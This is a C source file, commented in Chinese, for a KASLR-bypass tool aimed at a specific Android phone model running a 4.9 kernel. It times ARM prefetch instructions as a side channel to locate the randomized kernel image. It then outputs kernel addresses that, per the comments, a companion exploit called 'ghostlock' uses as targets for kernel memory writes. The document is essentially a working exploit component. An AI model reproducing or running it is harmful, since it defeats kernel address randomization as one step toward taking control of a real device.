/* slide_scan2.c — KASLR slide 读取器（OPPO A5 / PBBT30 / SDM450 / msm-4.9 / 4.9.82）
 *
 * 原理（A53 预取侧信道）：
 *   从 EL0 对内核 VA 发 PRFM（pldl1keep）。该指令永不产生异常：
 *     - 页表项存在但 EL0 无权限  -> 首次走表后建立 TLB 项，后续命中 TLB  => 极快
 *     - 页表项不存在            -> 每次都走三级表并失败，无 TLB 项      => 极慢
 *   因此"快"= 内核页已映射。实测本机：mapped≈184 tick / unmapped≈1184 tick（K=8000），差 6.4 倍。
 *
 * 扫描窗：0xffffff8000000000 + [0, 8GB)，步长 2MB（4096 个 granule）。
 *   ⚠ 早期版本只扫 4GB，实测出现过 slide=0x100200000(4.3GB) 的 boot，会漏判。
 *
 * 判定（★这是本工具的关键，不是简单的"取第一个连续段"）：
 *   内核映像在 vmalloc 半区占据固定形状，相对映像基址 B（= .text 起始）：
 *     [B-0x80000, B+0x1780000)  head+.text+.rodata  24MB -> 12 granule（必映射）
 *     [B+0x1780000, B+0x1B80000) .init               4MB ->  2 granule（free_initmem 后实测为"空洞"）
 *     [B+0x1B80000, B+0x2840B90) .data+.bss       12.3MB -> 6~7 granule（必映射）
 *   所以映像指纹 = 【前粒未映射】+【12 粒连续映射】+【.init 空洞（≥1 粒）】+【≥6 粒连续映射】
 *   其它映射段是启动期 vmalloc 分配（集中在低地址 k=64..230 一带，长短不一），不满足该指纹。
 *
 * ★为什么判定必须这么严（2026-10-24 起）：
 *   本工具的输出 SE/SE8 会被 ghostlock 直接当作**写入目标**。地址一旦打偏，
 *   `str x2,[x4]` 落在野页上就是 oops/panic（panic_on_oops=1）。所以本工具的
 *   失败模式必须是"拒绝给地址"，绝不能是"给个差不多的地址"。为此加了三道闸：
 *     闸1 校准闸：锚点自检失败 / 映射-未映射对比度 <2x  => CALIB-FAIL，直接退 4，不出 ADDR
 *                （旧版在锚点异常时会静默退化成 thr=120 固定阈值继续跑，这是误报来源之一）
 *     闸2 结构闸：只认【前空 + 12 连 + .init 空洞 + ≥6 连】。旧版给"单段 20~21 连"直接
 *                9 分（越过 8 分门槛）且**不要求前粒未映射** ⇒ 任意 ~40MB 的 vmalloc
 *                段都可能被当成映像。该形态已删除。
 *     闸3 复核闸：入选候选**重新以中位数测量** 21 个 granule 再验一遍，并要求
 *                映射/未映射两侧至少有 2 倍对比度；复核不过 => NO-PICK；
 *                复核后仍多候选且同分 => AMBIGUOUS（不猜）
 *   脚本侧（00/01/02）还有闸4：两次独立进程扫描结果必须一致才落笔。
 *
 * 退出码：
 *   0 给出唯一候选（打印 ADDR 行）   2 多候选无法消歧   3 未找到候选（NO-PICK）   4 校准失败
 *
 * 用法：
 *   ./slide_scan2          自动判定，打印 AUTO-PICK / VERIFY / ADDR
 *   ./slide_scan2 -v       额外打印锚点与全部映射段字符图
 *   ./slide_scan2 12       只打印长度 >= 12 的映射段
 *
 * 编译：aarch64-linux-android24-clang -O2 -o slide_scan2 slide_scan2.c
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <unistd.h>
#include <string.h>
#include <sched.h>
#include <sys/mman.h>

#define K 8000
#define N 4096                 /* 8GB / 2MB */
#define STEP 0x200000ULL
#define B0 0xffffff8000000000ULL

/* 指纹尺寸（granule 数） */
#define R1   12                /* head+.text+.rodata 24MB */
#define HOLE  2                /* .init 4MB */
#define R2    6                /* .data+.bss 12.3MB（实占 6.x 粒 ⇒ 至少 6 粒整） */
#define WIN  (1+R1+HOLE+R2+2)  /* 23：前粒 + run1 + hole + run2 + 映像尾两粒 */

/* 映像内部偏移（相对 .text 起点 B） */
#define OFF_TEXT2RO_END   0x1780000ULL   /* .text+.rodata 结束 = .init 起点 */
#define OFF_DATA_START    0x1B80000ULL   /* .data 起点 */
#define OFF_IMAGE_END     0x2840B90ULL   /* .bss 结束 */

static inline uint64_t rdvct(void){ uint64_t t; __asm__ __volatile__("mrs %0, cntvct_el0":"=r"(t)); return t; }
static inline void prfm(const void *p){ __asm__ __volatile__("prfm pldl1keep, [%0]"::"r"(p)); }
static inline void isb(void){ __asm__ __volatile__("isb"); }
static uint64_t meas_once(const void *p){ uint64_t t0,t1; isb(); t0=rdvct(); for(int i=0;i<K;i++) prfm(p); isb(); t1=rdvct(); return t1-t0; }
static int cmpu(const void*a,const void*b){ uint64_t x=*(const uint64_t*)a,y=*(const uint64_t*)b; return x<y?-1:(x>y?1:0); }
static uint64_t mmin(const void *p,int r){ uint64_t v[64]; if(r>64)r=64; for(int i=0;i<r;i++) v[i]=meas_once(p);
    uint64_t m=v[0]; for(int i=1;i<r;i++) if(v[i]<m)m=v[i]; return m; }
static uint64_t mmed(const void *p,int r){ uint64_t v[64]; if(r>64)r=64; for(int i=0;i<r;i++) v[i]=meas_once(p);
    qsort(v,r,sizeof(uint64_t),cmpu); return v[r/2]; }

/* 单 granule 判定值：两处探针取小（半满的 granule 记为"映射"） */
static uint64_t gran_min8(uintptr_t a, int r1, int r2){
    uint64_t m1 = mmin((void*)a, r1);
    uint64_t m2 = mmin((void*)(a+0x100000), r2);
    return m1<m2?m1:m2;
}
static uint64_t gran_med8(uintptr_t a, int r1, int r2){
    uint64_t m1 = mmed((void*)a, r1);
    uint64_t m2 = mmed((void*)(a+0x100000), r2);
    return m1<m2?m1:m2;
}

/* 严格指纹（窗口 w：w[0]=k-1 前粒，w[1..12]=k..k+11，w[13..14]=k+12..k+13，w[15..20]=k+14..k+19）
 *
 *   硬条件（缺一不可）：
 *     · 前粒未映射          —— 否则 run 起点不是基址（左侧被 vmalloc 合并）
 *     · k..k+11 全映射       —— head+.text+.rodata = 24MB，最硬的锚
 *     · k+14..k+19 全映射   —— .data+.bss 前 12MB，第二个硬锚（起点恰在 granule 边界）
 *     · k+12 / k+13 至少有 1 粒是空洞 —— 即 .init 被 free_initmem 释放过；
 *       该空洞位置固定（+12/+13），随机 vmalloc 段不可能恰好在此断两粒
 *   打分（用于在多个候选间消歧）：洞越"干净"分越高
 *     · 两粒都空（.init 完整释放）= 4    · 只有一粒空 = 3
 *   之所以不硬性要求"恰 2 粒空"：实测 .init 释放后其 granule 可能被 buddy 重新分出去，
 *   洞宽会变成 1；放宽到"≥1 粒空"既保住指纹强度，又不至于频繁 NO-PICK。 */
static int pat_hard(const uint64_t *w, uint64_t thr){
    /* ★不再要求 w[0]（k-1）未映射：映像左边常被相邻 vmalloc 合并（实测 k=177、
       左边 174..176 也映射），那会让真基址永远选不到（NO-PICK）。
       这里靠"12 连 + 空洞"自锁：若把 k 右移 1，窗口的 w[1..12] 就会含空洞粒 ⇒ 失配。*/
    for(int j=1;j<=R1;j++) if(w[j] > thr)   return 0;      /* run1：12 粒全映射 */
    for(int j=3+R1;j<3+R1+R2;j++) if(w[j] > thr) return 0;  /* run2：6 粒全映射 */
    if(!(w[1+R1] > thr || w[2+R1] > thr))   return 0;      /* .init 空洞至少 1 粒 */
    /* ★映像尾（正向约束）：内核映像总长固定 0x2840B90 ≈ 20.125 粒 ⇒ 基址粒 k 起
       k..k+20 共 21 粒映射（最后一粒只映射约 790KB/2MB，两处探针取小仍算映射）。
       ⇒ **k+20 必须映射**（正向，永远成立）。
       ⚠️ 不能要求 k+21 未映射：映像后面紧跟着 vmalloc 时它也是映射的
       （2026-10-25 实测：真值 k=175，k+21=196 被 vmalloc 占着，硬要求会误杀）。
       k+21 未映射只作加分项（见 pat_score / 复核段的 head_partial）。 */
    if(w[3+R1+R2]     > thr)  return 0;      /* k+20 必须映射（映像尾巴） */
    return 1;
}
static int pat_score(const uint64_t *w, uint64_t thr){
    if(!pat_hard(w,thr)) return 0;
    return 2 + (w[1+R1] > thr ? 1:0) + (w[2+R1] > thr ? 1:0)
             + (w[3+R1+R2+1] > thr ? 1:0);   /* k+21 未映射：加分（不强制） */
}

int main(int argc,char**argv){
    setvbuf(stdout,NULL,_IONBF,0);
    int verbose=0, minlen=0;
    for(int i=1;i<argc;i++){
        if(!strcmp(argv[i],"-v")) verbose=1;
        else minlen=atoi(argv[i]);
    }
    cpu_set_t s; CPU_ZERO(&s); CPU_SET(0,&s);
    if(sched_setaffinity(0,sizeof(s),&s)!=0) printf("# warn: setaffinity failed\n");

    char *u = mmap(0,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
    u[0]=1;

    /* ---- 闸1：锚点标定（三个必映射 / 两个必不映射的固定内核 VA） ---- */
    struct { uintptr_t va; const char *nm; int mapped; } anc[] = {
        {0xffffffc000000000ULL, "linear-map", 1},
        {0xffffffbf00000000ULL, "vmemmap",    1},
        {0xffffffbefe800000ULL, "fixmap",     1},
        {0xffffffb000000000ULL, "vmalloc-u1", 0},
        {0xffffffb600000000ULL, "vmalloc-u2", 0},
    };
    uint64_t map_min=~0ULL, un_min=~0ULL;
    if(verbose) printf("# ---- anchors ----\n");
    for(unsigned i=0;i<sizeof(anc)/sizeof(anc[0]);i++){
        uint64_t mn=mmin((void*)anc[i].va,9), md=mmed((void*)anc[i].va,9);
        if(verbose) printf("# %-11s 0x%016lx min=%-6llu med=%-6llu %s\n", anc[i].nm,(unsigned long)anc[i].va,
               (unsigned long long)mn,(unsigned long long)md, anc[i].mapped?"MAPPED":"UNMAPPED");
        if(anc[i].mapped){ if(map_min==~0ULL || mn>map_min) map_min=mn; }
        else            { if(un_min==~0ULL || mn<un_min) un_min=mn; }
    }
    /* 校准失败一律拒绝出地址：阈值一旦退化，"映射"与"未映射"就不可分 */
    if(map_min==~0ULL || un_min==~0ULL || !(map_min < un_min) || !(un_min > map_min*2)){
        printf("CALIB-FAIL mapped_min=%llu unmapped_min=%llu （锚点异常/对比度<2x，本机可能被抢占或降频）\n",
               (unsigned long long)map_min,(unsigned long long)un_min);
        return 4;
    }
    uint64_t thr = map_min + (un_min-map_min)/2;
    printf("# calib: mapped_min=%llu  unmapped_min=%llu  thr=%llu  ratio=%.2fx  (K=%d)\n",
           (unsigned long long)map_min,(unsigned long long)un_min,(unsigned long long)thr,
           un_min?(double)un_min/(double)(map_min?map_min:1):0.0, K);

    /* ---- 逐 granule 扫描 ---- */
    uint64_t *mv = malloc(sizeof(uint64_t)*N);
    char *line = malloc(N+1);
    for(int k=0;k<N;k++){
        uintptr_t a = B0 + (uintptr_t)k*STEP;
        mv[k]=gran_min8(a,3,2);
        int bu=(int)(mv[k]/32); if(bu>15)bu=15;
        line[k]=(bu<10)?('0'+bu):('a'+bu-10);
    }
    line[N]=0;
    if(verbose){
        printf("# ---- map (char = min/32, '1'=mapped) ----\n");
        for(int i=0;i<N;i+=64) printf("# k=%4d: %.64s\n", i, line+i);
    }

    /* ---- 提取映射段（给人看的 RUN 行 + 候选遍历用） ---- */
    typedef struct { int k, len; } run_t;
    run_t runs[512]; int nr=0;
    for(int k=0;k<N;){
        if(mv[k]<=thr){ int j=k; while(j<N && mv[j]<=thr) j++;
            if(nr<512){ runs[nr].k=k; runs[nr].len=j-k; nr++; } k=j; }
        else k++;
    }
    int pr = minlen? minlen : 4;
    printf("# ---- mapped runs (len>=%d of %d) ----\n", pr, N);
    for(int i=0;i<nr;i++) if(runs[i].len>=pr)
        printf("RUN k=%d..%d len=%d start=0x%016llx base=+0x80000=0x%016llx\n",
               runs[i].k, runs[i].k+runs[i].len-1, runs[i].len,
               (unsigned long long)(B0+(uint64_t)runs[i].k*STEP),
               (unsigned long long)(B0+(uint64_t)runs[i].k*STEP+0x80000));

    /* ---- 闸2：严格结构判定（形态 B 单段长连不再单独入选） ---- */
    int cand[16]; int nc=0;
    for(int k=1;k+ (WIN-2) < N && nc<16;k++){
        uint64_t w[WIN];
        for(int j=0;j<WIN;j++) w[j]=mv[k-1+j];
        if(pat_hard(w,thr)) cand[nc++]=k;
    }
    if(nc==0){
        printf("NO-PICK （未找到符合映像指纹的候选；可能开机早期 .init 未释放 / 映射异常）\n");
        return 3;
    }

    /* ---- 闸3：候选复核（中位数重测 21 粒 + 对比度检查） ---- */
    int pass[16], pscore[16]; int np=0;
    for(int i=0;i<nc;i++){
        int k=cand[i];
        uint64_t w[WIN];
        for(int j=0;j<WIN;j++) w[j]=gran_med8(B0+(uintptr_t)(k+j-1)*STEP,7,5);
        /* lo = 映射侧最大；hi = **空洞侧**最小。
           ★只取空洞那两粒当"未映射侧"：k-1（w[0]）可能被相邻 vmalloc 合并成映射，
           把它算进未映射侧会得出 hi≈184 ⇒ 对比度判定必然失败（实测踩过）。 */
        uint64_t lo=0, hi=~0ULL;
        for(int j=1;j<=R1;j++) if(w[j]>lo) lo=w[j];
        for(int j=3+R1;j<3+R1+R2;j++) if(w[j]>lo) lo=w[j];
        for(int j=1+R1;j<=2+R1;j++) if(w[j]<hi) hi=w[j];
        int hard = pat_hard(w,thr);
        int ok = hard && (hi > lo*2);                /* 复核还要求两侧 ≥2x 对比度 */
        /* ★head_partial：内核映像从「基址粒 k 的 +0x80000」开始 ⇒ granule k 的前 512KB
           不属于映像。若粒首未映射、+1MB 映射，说明映像正好从这一粒的 512KB 处开始
           ⇒ 真基址的强证据（能把"差一粒"的伪候选掐掉，2026-10-25 实测需要）。
           只用中位数、单点测量，不影响原有 gran_min8 的取小逻辑。 */
        uint64_t h0 = mmed((void*)(B0+(uintptr_t)k*STEP), 7);
        uint64_t h1 = mmed((void*)(B0+(uintptr_t)k*STEP+0x100000), 5);
        int head_partial = (h0 > thr) && (h1 <= thr);
        if(verbose)
            printf("# verify k=%d: pat=%s sep=%s head=%s(h0=%llu h1=%llu) hole=%llu/%llu k20=%llu k21=%llu\n",
                   k, hard?"ok":"FAIL", (hi>lo*2)?"ok":"weak",
                   head_partial?"PARTIAL":"full",
                   (unsigned long long)h0,(unsigned long long)h1,
                   (unsigned long long)w[1+R1],(unsigned long long)w[2+R1],
                   (unsigned long long)w[3+R1+R2],(unsigned long long)w[3+R1+R2+1]);
        if(ok){ pass[np]=k; pscore[np]=pat_score(w,thr) + (head_partial?2:0); np++; }
    }
    if(np==0){
        printf("NO-PICK （候选 %d 个，复核全部不过；本机信号不足或指纹不完整）\n", nc);
        return 3;
    }
    {
        int best=0, tie=0;
        for(int i=1;i<np;i++){
            if(pscore[i]>pscore[best]){ best=i; tie=0; }
            else if(pscore[i]==pscore[best]) tie=1;
        }
        if(tie){
            printf("AMBIGUOUS （复核后有 %d 个同分候选：", np);
            for(int i=0;i<np;i++) printf(" k=%d(score=%d)", pass[i], pscore[i]);
            printf(" ；拒绝出地址）\n");
            return 2;
        }
        if(np>1) printf("# note: %d 个候选通过复核，按指纹完整度取 k=%d（score=%d）\n",
                       np, pass[best], pscore[best]);
        pass[0]=pass[best]; np=1;
    }

    {
        int k=pass[0], len=0;
        for(int t=k;t<N && mv[t]<=thr;t++) len++;      /* 从基址起连续映射粒数 */
        uintptr_t base = B0 + (uint64_t)k*STEP + 0x80000;
        uintptr_t slide = base - 0xffffff8000080000ULL;
        printf("AUTO-PICK k=%d len=%d\n", k, len);
        printf("  BASE(.text) = 0x%016llx   SLIDE = 0x%llx\n",
               (unsigned long long)base, (unsigned long long)slide);
        printf("  check: .init hole at k=%d..%d  .data starts 0x%016llx  image ends 0x%016llx\n",
               k+R1, k+R1+1,
               (unsigned long long)(base+OFF_DATA_START), (unsigned long long)(base+OFF_IMAGE_END));
        printf("  verify: calib=%.2fx  strict=ok  remeasure=ok\n",
               un_min?(double)un_min/(double)(map_min?map_min:1):0.0);
        /* ★ 机器可读行：设备端脚本直接 eval 这一行，避免在 shell 里做 64 位算术 */
        printf("ADDR SLIDE=0x%llx BASE=0x%llx SE=0x%llx SE8=0x%llx PO=0x%llx PO8=0x%llx\n",
            (unsigned long long)slide,
            (unsigned long long)base,
            (unsigned long long)(0xffffff8001de2000ULL + slide),
            (unsigned long long)(0xffffff8001de2008ULL + slide),
            (unsigned long long)(0xffffff8001de99d8ULL + slide),
            (unsigned long long)(0xffffff8001de99e0ULL + slide));
    }
    return 0;
}
